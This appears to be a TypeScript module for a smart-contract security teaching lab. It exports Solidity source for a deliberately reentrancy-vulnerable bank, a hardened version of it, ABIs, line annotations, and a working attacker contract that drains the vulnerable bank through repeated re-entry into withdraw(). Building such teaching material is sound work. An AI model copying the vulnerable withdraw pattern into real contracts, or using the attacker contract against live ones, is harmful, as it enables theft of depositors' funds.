export const VULNERABLE_BANK_SOURCE = `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/**
 * @title VulnerableBank
 * @notice EDUCATIONAL CONTRACT ONLY — INTENTIONALLY VULNERABLE TO REENTRANCY.
 *         Do NOT deploy this contract with real funds on mainnet.
 *
 * @dev Demonstrates how violating the Checks-Effects-Interactions (CEI) pattern
 *      allows a malicious contract to re-enter \`withdraw()\` before its balance
 *      is updated, draining ETH that belongs to other depositors.
 */
contract VulnerableBank {
    /// @notice Tracks each depositor's ETH balance in wei.
    mapping(address => uint256) public balances;

    event Deposited(address indexed user, uint256 amount);
    event Withdrawn(address indexed user, uint256 amount);

    /**
     * @notice Deposit ETH into the bank.
     */
    function deposit() external payable {
        require(msg.value > 0, "Deposit must be greater than 0");
        balances[msg.sender] += msg.value;
        emit Deposited(msg.sender, msg.value);
    }

    /**
     * @notice Withdraw your entire deposited ETH balance.
     * @dev VULNERABILITY EXPLANATION:
     *      1. CHECK: \`uint256 bal = balances[msg.sender]; require(bal > 0, ...);\`
     *         At this point, the attacker's balance is still > 0.
     *      2. INTERACTION (WRONG ORDER!): \`payable(msg.sender).call{value: bal}("")\`
     *         Sending ETH via \`.call\` transfers execution control to \`msg.sender\`.
     *         If \`msg.sender\` is a smart contract, its \`receive()\` or \`fallback()\`
     *         function runs immediately. Inside \`receive()\`, the attacker can call
     *         \`VulnerableBank.withdraw()\` again!
     *      3. EFFECT (TOO LATE!): \`balances[msg.sender] = 0;\`
     *         Because state is updated AFTER the external call, every re-entrant
     *         call sees the original \`balances[msg.sender]\` and passes the check
     *         again, draining the contract's ETH until the bank is empty or the
     *         attacker stops.
     *         Note: Using \`= 0\` (assignment) instead of \`-= bal\` also avoids
     *         Solidity 0.8+ arithmetic underflow reverts when the call stack unwinds.
     */
    function withdraw() external {
        // 1. Check
        uint256 bal = balances[msg.sender];
        require(bal > 0, "Insufficient balance");

        // 2. Interaction BEFORE Effect (Reentrancy Vulnerability!)
        (bool success, ) = payable(msg.sender).call{value: bal}("");
        require(success, "ETH transfer failed");

        // 3. Effect (Updated too late — attacker already re-entered above)
        balances[msg.sender] = 0;

        emit Withdrawn(msg.sender, bal);
    }

    /**
     * @notice Returns the total ETH held by this contract.
     */
    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}`;

export const SECURE_BANK_SOURCE = `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/utils/ReentrancyGuard.sol";

/**
 * @title SecureBank
 * @notice Hardened bank contract protected against reentrancy attacks.
 *
 * @dev Uses defense-in-depth compared to \`VulnerableBank\`:
 *      1. Inherits OpenZeppelin's \`ReentrancyGuard\` and applies \`nonReentrant\` to \`withdraw()\`,
 *         which sets a storage mutex lock so any nested re-entry reverts immediately.
 *      2. Strictly follows the Checks-Effects-Interactions (CEI) pattern:
 *         \`balances[msg.sender] = 0\` is updated BEFORE the external \`.call{value: bal}("")\`.
 *         Even without \`nonReentrant\`, CEI prevents single-function reentrancy.
 */
contract SecureBank is ReentrancyGuard {
    /// @notice Tracks each depositor's ETH balance in wei.
    mapping(address => uint256) public balances;

    error ZeroDeposit();
    error InsufficientBalance();
    error TransferFailed();

    event Deposited(address indexed user, uint256 amount);
    event Withdrawn(address indexed user, uint256 amount);

    /**
     * @notice Deposit ETH into the bank.
     */
    function deposit() external payable {
        if (msg.value == 0) revert ZeroDeposit();
        balances[msg.sender] += msg.value;
        emit Deposited(msg.sender, msg.value);
    }

    /**
     * @notice Withdraw your entire deposited ETH balance safely.
     * @dev Compared to \`VulnerableBank.withdraw()\`:
     *      - \`nonReentrant\` blocks any recursive call into \`withdraw()\`.
     *      - State (\`balances[msg.sender] = 0\`) is updated BEFORE the external call,
     *        so even if an external call were somehow re-entered, balance is already 0.
     */
    function withdraw() external nonReentrant {
        // 1. Checks
        uint256 bal = balances[msg.sender];
        if (bal == 0) revert InsufficientBalance();

        // 2. Effects (State updated BEFORE external interaction)
        balances[msg.sender] = 0;

        // 3. Interactions (External call happens last)
        (bool success, ) = payable(msg.sender).call{value: bal}("");
        if (!success) revert TransferFailed();

        emit Withdrawn(msg.sender, bal);
    }

    /**
     * @notice Returns the total ETH held by this contract.
     */
    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}`;

export const REENTRANCY_ATTACKER_SOURCE = `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVulnerableBank {
    function deposit() external payable;
    function withdraw() external;
    function getBalance() external view returns (uint256);
}

/**
 * @title ReentrancyAttacker
 * @notice Controlled educational exploit contract for local & testnet lab use.
 */
contract ReentrancyAttacker {
    address public owner;
    IVulnerableBank public targetBank;
    uint256 public attackAmount;
    uint256 public maxIterations = 5;
    uint256 public currentIteration;

    event AttackStarted(address indexed target, uint256 initialDeposit, uint256 bankBalance);
    event ReentrancyStep(uint256 indexed iteration, uint256 amountWithdrawn, uint256 remainingBankBalance);
    event AttackCompleted(uint256 totalLoot, uint256 iterationsExecuted);
    event LootRecovered(address indexed owner, uint256 amount);

    modifier onlyOwner() {
        require(msg.sender == owner, "Only owner");
        _;
    }

    constructor(address _targetBank) {
        owner = msg.sender;
        targetBank = IVulnerableBank(_targetBank);
    }

    function attack(uint256 _maxIterations) external payable onlyOwner {
        require(msg.value >= 1 ether, "Need >= 1 ETH to seed attack");
        require(_maxIterations > 0 && _maxIterations <= 20, "Iterations 1..20");

        attackAmount = msg.value;
        maxIterations = _maxIterations;
        currentIteration = 0;

        emit AttackStarted(address(targetBank), msg.value, address(targetBank).balance);

        targetBank.deposit{value: msg.value}();
        targetBank.withdraw();

        emit AttackCompleted(address(this).balance, currentIteration);
    }

    receive() external payable {
        if (
            msg.sender == address(targetBank) &&
            currentIteration < maxIterations &&
            address(targetBank).balance >= attackAmount
        ) {
            currentIteration++;
            emit ReentrancyStep(currentIteration, msg.value, address(targetBank).balance);
            targetBank.withdraw();
        }
    }

    function withdrawLoot() external onlyOwner {
        uint256 loot = address(this).balance;
        require(loot > 0, "No loot to recover");
        (bool sent, ) = payable(owner).call{value: loot}("");
        require(sent, "Loot transfer failed");
        emit LootRecovered(owner, loot);
    }
}`;

export const BANK_ABI = [
  'function deposit() external payable',
  'function withdraw() external',
  'function getBalance() external view returns (uint256)',
  'function balances(address) external view returns (uint256)',
  'event Deposited(address indexed user, uint256 amount)',
  'event Withdrawn(address indexed user, uint256 amount)',
];

export const ATTACKER_ABI = [
  'function owner() external view returns (address)',
  'function targetBank() external view returns (address)',
  'function attack(uint256 _maxIterations) external payable',
  'function withdrawLoot() external',
  'event AttackStarted(address indexed target, uint256 initialDeposit, uint256 bankBalance)',
  'event ReentrancyStep(uint256 indexed iteration, uint256 amountWithdrawn, uint256 remainingBankBalance)',
  'event AttackCompleted(uint256 totalLoot, uint256 iterationsExecuted)',
  'event LootRecovered(address indexed owner, uint256 amount)',
];

export const VULNERABLE_LINES: Record<number, { severity: 'critical' | 'warning'; note: string }> = {
  53: {
    severity: 'critical',
    note: 'External ETH call sends funds & yields execution control to msg.sender BEFORE balance is zeroed.',
  },
  54: {
    severity: 'warning',
    note: 'require(success) waits until after recursive re-entry has already drained the bank.',
  },
  57: {
    severity: 'critical',
    note: 'State update (balances[msg.sender] = 0) occurs AFTER the external call — classic CEI violation.',
  },
};

export const SECURE_LINES: Record<number, { type: 'guard' | 'effect' | 'interaction'; note: string }> = {
  44: {
    type: 'guard',
    note: 'OpenZeppelin nonReentrant mutex blocks any recursive call back into withdraw().',
  },
  50: {
    type: 'effect',
    note: 'EFFECT first: balances[msg.sender] is set to 0 BEFORE any external ETH transfer.',
  },
  53: {
    type: 'interaction',
    note: 'INTERACTION last: external call happens only after state is safely updated.',
  },
};
